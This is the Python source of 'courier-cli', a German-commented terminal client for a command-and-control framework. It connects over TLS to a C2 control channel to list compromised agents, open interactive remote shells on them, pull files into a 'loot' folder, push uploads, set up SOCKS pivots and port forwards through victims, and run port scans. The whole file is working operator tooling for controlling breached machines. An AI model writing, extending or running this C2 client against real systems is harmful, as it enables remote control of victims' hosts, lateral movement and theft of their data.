"""courier-cli — Terminal-Client fuer den C2.

Verbindet sich per TLS mit dem Kontrollkanal (Default 127.0.0.1:8788) und bietet
dieselben Moeglichkeiten wie die Web-UI: Agents waehlen, Shell, Dateien, Pivot, Scan.

Beispiele:
  python3 -m payloads.c2.cli --token <token>
  python3 -m payloads.c2.cli --host 10.10.14.5 --ca data/control.pem --token <token>
  python3 -m payloads.c2.cli --token <token> --exec 'sessions; use <id>; verb pwd'

In der Shell beendet Strg-] den Stream (zurueck zur Eingabe).
"""
import argparse
import asyncio
import base64
import json
import os
import ssl
import sys

from . import proto as P

HELP = """\
sessions              Agents auflisten          use <id>   Agent waehlen
shell                 PTY oeffnen (Strg-] raus)  verb <x>   Befehl/Verb senden
get <pfad> [lokal]    Download                  put <lokal> [remote]  Upload
socks on [port]|off|status                       fwd list|add <port|0> <ziel>|del <name>
scan <hosts> <ports>  CONNECT-Scan              kill       Agent beenden
exit                  beenden
"""


class Cli:
    def __init__(self, reader, writer, loot):
        self.r, self.w = reader, writer
        self.loot = loot
        self.session = None
        self.in_shell = False
        self.pending_shell = False
        self.pre_out = bytearray()
        self.shell_ssid = None
        self.expect = None
        self.xfer = None
        self.buf = b""
        self.out_n = 0
        self.closed = asyncio.Event()

    # ---------- Transport ----------
    async def send(self, line):
        self.w.write((line + "\n").encode())
        await self.w.drain()

    async def read_loop(self):
        try:
            while True:
                line = await self.r.readline()
                if not line:
                    break
                self.buf += line
                if not self.buf.endswith(b"\n"):
                    continue
                text, self.buf = self.buf[:-1].decode(errors="replace"), b""
                await self.on_line(text)
        except (ConnectionError, OSError):
            pass
        self.closed.set()

    async def on_line(self, line):
        cmd, _, arg = line.partition(" ")
        if cmd == "evt":
            await self.on_event(json.loads(arg))
            return
        if cmd == "sh":
            data = base64.b64decode(arg)
            if self.in_shell:
                os.write(1, data)
            elif self.pending_shell:
                self.pre_out += data
            return
        if cmd == "sh-end":
            self.in_shell = False
            return
        if cmd == "xfer-part":
            if self.xfer is not None:
                self.xfer["parts"].append(base64.b64decode(arg))
            return
        if cmd == "xfer-end":
            if self.xfer is not None:
                info = json.loads(arg)
                data = b"".join(self.xfer["parts"])
                target = self.xfer.get("local") or os.path.join(
                    self.loot, os.path.basename(info["name"]))
                os.makedirs(os.path.dirname(target) or ".", exist_ok=True)
                with open(target, "wb") as fh:
                    fh.write(data)
                print(f"[gespeichert] {target} ({len(data)} B)")
                self.xfer = None
                self._resolve(("ok", None))
            return
        if cmd == "ok":
            if self.expect and not self.expect.done():
                self.expect.set_result(("ok", arg))
            elif arg:
                print(arg)
            return
        if cmd == "err":
            if self.expect and not self.expect.done():
                self.expect.set_result(("err", arg))
            else:
                print(f"[fehler] {arg}")
            return
        if cmd == "list":
            self._print_list(json.loads(arg))
            if self.expect and not self.expect.done():
                self.expect.set_result(("list", arg))
            return
        print(line)

    def _resolve(self, value):
        if self.expect and not self.expect.done():
            self.expect.set_result(value)

    def _print_list(self, rows):
        if not rows:
            print("(leer)")
            return
        for r in rows:
            if "addr" in r:
                meta = r.get("meta") or {}
                desc = " ".join(filter(None, [meta.get("user"), meta.get("os")]))
                mark = "*" if r["id"] == self.session else " "
                print(f"{mark}{r['id']}  {r['addr']}  {desc}  idle {r['idle']}s")
            elif "target" in r:
                print(f"{r['name']}  127.0.0.1:{r['bind']} -> {r['target']}")

    async def on_event(self, evt):
        t = evt.get("t")
        if t == "session":
            if evt.get("gone"):
                print(f"\n[-] {evt['gone']} weg")
                if evt["gone"] == self.session:
                    self.session = None
            else:
                s = evt["session"]
                meta = s.get("meta", {})
                print(f"\n[+] {s['id']} {s['addr']} {meta.get('user', '')} {meta.get('os', '')}")
        elif t == "out":
            self.out_n += 1
            if not self.in_shell:
                os.write(1, evt.get("d", "").encode())
        elif t == "xfer":
            print(f"\n[transfer] {evt['state']}: {evt.get('name')} ({evt.get('size')} B)")
        elif t == "xfer_in":
            print(f"\n[upload] {evt.get('msg')}")
        elif t == "scan":
            if evt.get("open"):
                print(f"  offen: {evt['host']}:{evt['port']}")
        elif t == "scan_done":
            print("  scan fertig")
        elif t == "pivot":
            print(f"\n[pivot] {evt.get('kind')} {evt.get('target')}")
        elif t == "warn":
            print(f"\n[!] {evt.get('msg')}")

    # ---------- Shell ----------
    async def start_shell(self):
        if not self.session:
            print("keine Session")
            return
        self.pending_shell = True
        self.pre_out.clear()
        self.expect = asyncio.get_running_loop().create_future()
        await self.send("shell")
        kind, val = await self.expect
        self.expect = None
        if kind != "ok":
            self.pending_shell = False
            print(f"shell: {val}")
            return
        self.shell_ssid = int(val or 0)
        self.in_shell = True
        print(f"[shell {self.shell_ssid}] Strg-] beendet")
        if self.pre_out:
            os.write(1, bytes(self.pre_out))
            self.pre_out.clear()
        self.pending_shell = False
        await self.raw_loop()

    async def raw_loop(self):
        restore = None
        if os.isatty(0):
            import termios
            import tty
            restore = termios.tcgetattr(0)
            tty.setraw(0)
        try:
            while self.in_shell:
                try:
                    data = await asyncio.to_thread(os.read, 0, 1024)
                except OSError as exc:
                    break
                if not data:
                    break
                if b"\x1d" in data:
                    head, _, _ = data.partition(b"\x1d")
                    if head:
                        await self.send("in " + base64.b64encode(head).decode())
                    break
                await self.send("in " + base64.b64encode(data).decode())
        finally:
            if restore:
                import termios
                termios.tcsetattr(0, termios.TCSADRAIN, restore)
            self.in_shell = False
            await self.send("shell-close")
            print("\n[shell zu]")

    # ---------- Befehle ----------
    async def _reply(self, line):
        self.expect = asyncio.get_running_loop().create_future()
        await self.send(line)
        kind, val = await self.expect
        self.expect = None
        return kind, val

    async def settle(self, idle=1.5, first=1.5, cap=25.0):
        """Auf Agent-Ausgabe warten; langsame Transporte (PHP) brauchen Luft.

        Kehrt zurueck, sobald mindestens `first` Sekunden vergangen sind und
        `idle` Sekunden keine neue Ausgabe mehr kam (oder `cap` erreicht ist).
        """
        loop = asyncio.get_running_loop()
        start = loop.time()
        last = start
        seen = self.out_n
        while True:
            await asyncio.sleep(0.1)
            now = loop.time()
            if self.out_n != seen:
                seen = self.out_n
                last = now
            elif now - last >= idle and now - start >= first:
                return
            if now - start >= cap:
                return

    async def command(self, line):
        cmd, _, arg = line.partition(" ")
        cmd = cmd.strip()
        if not cmd:
            return True
        if cmd == "help":
            print(HELP)
            return True
        if cmd in ("exit", "quit"):
            await self.send("quit")
            return False
        if cmd in ("ls", "sessions"):
            await self.send("sessions")
            return True
        if cmd == "use":
            kind, val = await self._reply("use " + arg.strip())
            if kind == "ok":
                self.session = json.loads(val)["id"]
                print(f"-> {self.session}")
            else:
                print(val)
            return True
        if cmd == "shell":
            await self.start_shell()
            return True
        if cmd in ("verb", "!"):
            await self._reply("verb " + arg)
            await self.settle()
            return True
        if cmd == "kill":
            await self.send("kill")
            self.session = None
            return True
        if cmd in ("socks", "fwd", "scan"):
            kind, val = await self._reply(f"{cmd} {arg}")
            if kind == "err":
                print(val)
            elif kind == "ok" and val:
                print(val)
            return True

        if cmd == "get":
            path, _, local = arg.partition(" ")
            if not path:
                print("get <pfad> [lokal]")
                return True
            self.xfer = {"parts": [], "local": local.strip() or None}
            kind, val = await self._reply("get " + path.strip())
            if kind == "err":
                self.xfer = None
                print(val)
            return True

        if cmd == "put":
            local, _, remote = arg.partition(" ")
            local = os.path.expanduser(local.strip())
            if not local:
                print("put <lokal> [remote]")
                return True
            try:
                with open(local, "rb") as fh:
                    data = fh.read()
            except OSError as exc:
                print(exc)
                return True
            name = remote.strip() or os.path.basename(local)
            kind, val = await self._reply(
                f"put {name} {len(data)} {P.fnv64(data):016x}")
            if kind != "ok":
                print(val)
                return True
            for off in range(0, len(data), 1000):
                await self.send("put-data " + base64.b64encode(data[off:off + 1000]).decode())
            kind, val = await self._reply("put-end")
            print(val if kind == "err" else f"hochgeladen: {name} ({len(data)} B)")
            return True

        print("unbekannt ('help')")
        return True


def build_ssl(args):
    if args.insecure or not args.ca:
        return ssl._create_unverified_context()
    ctx = ssl.create_default_context(cafile=args.ca)
    ctx.check_hostname = False        # CN ist generisch, Kette wird geprueft
    return ctx


async def run(args):
    ctx = build_ssl(args)
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(args.host, args.port, ssl=ctx,
                                    server_hostname=args.host), 10)
    except (OSError, ssl.SSLError) as exc:
        print(f"Verbindung fehlgeschlagen: {exc}")
        return 2
    writer.write((f"auth {args.token}\n").encode())
    await writer.drain()
    hello = await reader.readline()
    if not hello.startswith(b"ok"):
        print(hello.decode(errors="replace").strip() or "Auth fehlgeschlagen")
        writer.close()
        return 3
    print(f"verbunden: {hello.decode().strip()[3:]}")

    cli = Cli(reader, writer, args.loot)
    reader_task = asyncio.create_task(cli.read_loop())

    if args.exec:
        for cmd in args.exec.split(";"):
            if not await cli.command(cmd.strip()):
                break
            await asyncio.sleep(0.35)
        await cli.settle()                 # Rest-Ausgabe noch abholen
        await cli.send("quit")
    else:
        print(HELP)
        while not cli.closed.is_set():
            try:
                line = await asyncio.to_thread(input, "c2> ")
            except EOFError:
                break
            if not await cli.command(line.strip()):
                break
    try:
        await asyncio.wait_for(cli.closed.wait(), 5)
    except asyncio.TimeoutError:
        pass
    reader_task.cancel()
    writer.close()
    return 0


def main():
    ap = argparse.ArgumentParser(description="Courier-CLI (Terminal statt Browser)")
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8788)
    ap.add_argument("--token", default=os.environ.get("COURIER_TOKEN", ""))
    ap.add_argument("--ca", default=None, help="Server-Zertifikat pruefen")
    ap.add_argument("--insecure", action="store_true", help="Zertifikat ignorieren")
    ap.add_argument("--loot", default="loot-cli", help="Ablage fuer Downloads")
    ap.add_argument("--exec", default=None, help="Befehle mit ';' getrennt ausfuehren")
    args = ap.parse_args()
    if not args.token:
        ap.error("--token (oder COURIER_TOKEN) fehlt")
    try:
        sys.exit(asyncio.run(run(args)))
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()

